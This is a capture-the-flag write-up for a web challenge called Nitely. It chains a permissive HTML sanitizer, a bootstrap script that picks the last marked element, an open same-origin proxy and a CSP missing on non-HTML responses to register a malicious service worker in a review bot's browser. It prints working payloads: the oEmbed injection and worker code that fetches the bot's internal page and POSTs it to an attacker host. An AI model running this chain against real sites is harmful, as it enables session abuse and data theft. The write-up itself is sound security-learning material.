# Nitely

## Summary

the flag is stored at startup in private_links, labelled "Production deploy key"

```python
db.execute(
    "INSERT OR IGNORE INTO private_links (label, value) VALUES (?, ?)",
    ("Production deploy key", app.config["FLAG"]),
)
```

nothing reads that table except /internal/review, which is behind mod_required, in practice the review bot is the only one to ever see it

## Code analysis

when you submit a link the server goes fetch it and makes a preview with fetch_preview(). preview.py isn't in the "partial" handout, too bad, but its output lands in preview_html and submitted.html prints it with |safe

```html
<p class="link-title">
  {% if link.preview_html %}{{ link.preview_html|safe }}{% else %}{{ link.title }}{% endif %}
</p>
```

and that page is exactly what the bot opens. every POST /links calls dispatch_review(), /admin/next redirects the bot to /submitted/<id>?k=... of the oldest pending link, so each submission gets looked at by a logged mod

html injection alone doesn't go far though, on the html pages the CSP is script-src 'self' and connect-src 'self', no inline script and no fetch to my server from the page

then i went read base.html. every page extends it, and in the head there's this pair

```html
<link class="preview-runtime" href="{{ url_for('preview_runtime') }}">
<script src="{{ url_for('static', filename='preview-bootstrap.js') }}" defer></script>
```

preview-bootstrap.js grabs the last `.preview-runtime` of the document, not the first one

```js
const runtimes = document.querySelectorAll(".preview-runtime");
const config = runtimes[runtimes.length - 1];
if (!config || !("serviceWorker" in navigator)) return;

const script = config.getAttribute("href");
if (!script) return;

navigator.serviceWorker.register(script, { scope: "/" }).catch(() => {

});
```

with defer it runs only after the whole page is parsed, and my preview sits in the body, after the head. slip an element with class preview-runtime and a href in it, mine is the last one, and my href is what gets registered as service worker on scope /

it still has to be a same-origin script with a javascript mime type. /proxy does exactly that, it fetches any public url and keeps the upstream content-type

```python
@app.get("/proxy")
def proxy():
    target = request.args.get("url", "").strip()
    ...
    resp = Response(data, content_type=content_type)
    resp.headers["Cache-Control"] = "public, max-age=300"
    resp.headers["X-Content-Type-Options"] = "nosniff"
    return resp
```

/proxy lives at the root, so a worker from /proxy?url=... takes scope / without any Service-Worker-Allowed. and the CSP? the security_headers hook only puts it on text/html

```python
if resp.mimetype == "text/html":
    resp.headers.setdefault(
        "Content-Security-Policy",
        ...
```

my worker runs with no CSP at all then, it can fetch /internal/review with the bot cookie (same-origin, SameSite=Lax doesn't care) and send the page wherever i want

## Exploitation

the preview is built from the oEmbed of the destination, so my page behind a cloudflared tunnel only needs the discovery link

```html
<!doctype html><html><head><title>my cool page</title>
<link rel="alternate" type="application/json+oembed" href="BASE/oembed?format=json">
</head><body>hello</body></html>
```

BASE is replaced by the tunnel url by a small python server, it also logs each request with the body

no source for the sanitizer, so i threw stuff at it. in my first oembed html there was a b, a script, a link class=preview-runtime, an img onerror and a javascript: link, and this is all that came back

```html
<p class="link-title">
  bold<a href="#">j</a>
</p>
```

allowlist then, the tags go away but their text stays, and the a survives with # in place of my javascript: href

for the second try i sent a bunch of a variants (class, absolute href, relative href, other attributes) plus other tags carrying a class, the first variant was

```html
<a class="preview-runtime" href="/proxy?url=BASE/sw.js">A1</a>
```

and the server gave back

```html
<p class="link-title">
  <a class="preview-runtime" href="/proxy?url=BASE/sw.js">A1</a>A2A3S4P5D6E7STC8ABSVMUPSP
</p>
```

A1 is untouched, the class and the /proxy href both, and that's all i needed. a few seconds after, the bot registers it in my log

```text
2026-12-11T16:00:04.615275 GET /oembed?format=json UA=NitelyPreview/1.0
2026-12-11T16:00:07.490293 GET /sw.js UA=NitelyPreview/1.0
```

NitelyPreview as UA on sw.js is normal, /proxy is the one fetching the script for the bot browser

i made the worker leak right at install, no need to wait until the bot navigates somewhere, the fetch handler is only a backup

```js
const B = "BASE";
let done = false;
async function leak(tag) {
  try {
    const r = await fetch("/internal/review", { credentials: "include" });
    const t = await r.text();
    await fetch(B + "/exfil?tag=" + tag + "&scope=" + encodeURIComponent(self.registration.scope), { method: "POST", mode: "no-cors", body: r.status + "\n" + t });
  } catch (e) {
    fetch(B + "/err?e=" + encodeURIComponent(String(e)), { mode: "no-cors" });
  }
}
self.addEventListener("install", (e) => { self.skipWaiting(); e.waitUntil(leak("install")); });
self.addEventListener("activate", (e) => { e.waitUntil(Promise.all([self.clients.claim(), leak("activate")])); });
self.addEventListener("fetch", (e) => {
  if (!done && e.request.mode === "navigate") { done = true; e.waitUntil(leak("nav")); }
});
```

the `?v=3` you'll see on the worker url is there to force a new install, in case an older version of the script is already registered on the scope

## Steps to reproduce

1. serve the page above, the worker as text/javascript, and an oembed with this json

```json
{"version": "1.0", "type": "rich", "title": "T", "html": "<a class=\"preview-runtime\" href=\"/proxy?url=BASE/sw.js?v=3\">x</a>"}
```

2. submit the page through the form of the home page

![submit](img/nitely/screen1.png)

it lands you on /submitted/<id>?k=..., the `x` is the a from my oembed, hover it and you see the href the sanitizer left

![submitted](img/nitely/screen2.png)

open that href, it's my worker, as javascript, served from the nitely origin

![proxy](img/nitely/screen3.png)

your own browser registers it too when it opens the submitted page, same as the bot, serviceworker-internals lists scope / and the /proxy script (a normal user just gets 403 on /internal/review)

![serviceworker-internals](img/nitely/screen4.png)

3. few seconds later the bot does the same, and the worker POSTs me the review page

```text
2026-12-11T23:30:39.842875 GET /oembed?format=json UA=NitelyPreview/1.0
2026-12-11T23:30:42.329683 GET /sw.js?v=3 UA=NitelyPreview/1.0
2026-12-11T23:30:42.622169 POST /exfil?tag=install&scope=http%3A%2F%2Flocalhost%3A3000%2F UA=Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/156.0.8078.80 Safari/537.36
```

![listener](img/nitely/screen5.png)

look at the scope, the bot is on plain http://localhost:3000, but localhost counts as a secure context so serviceWorker is there anyway, and the flag is in the body

```html
<h1>Internal review</h1>
<p class="muted">Resources for the review bot.</p>
<article class="card">
  <h2>Production deploy key</h2>
  <code>...</code>
</article>
<article class="card">
  <h2>Review queue endpoint</h2>
  <code>https://vault.internal/nitely/review-queue</code>
</article>
```
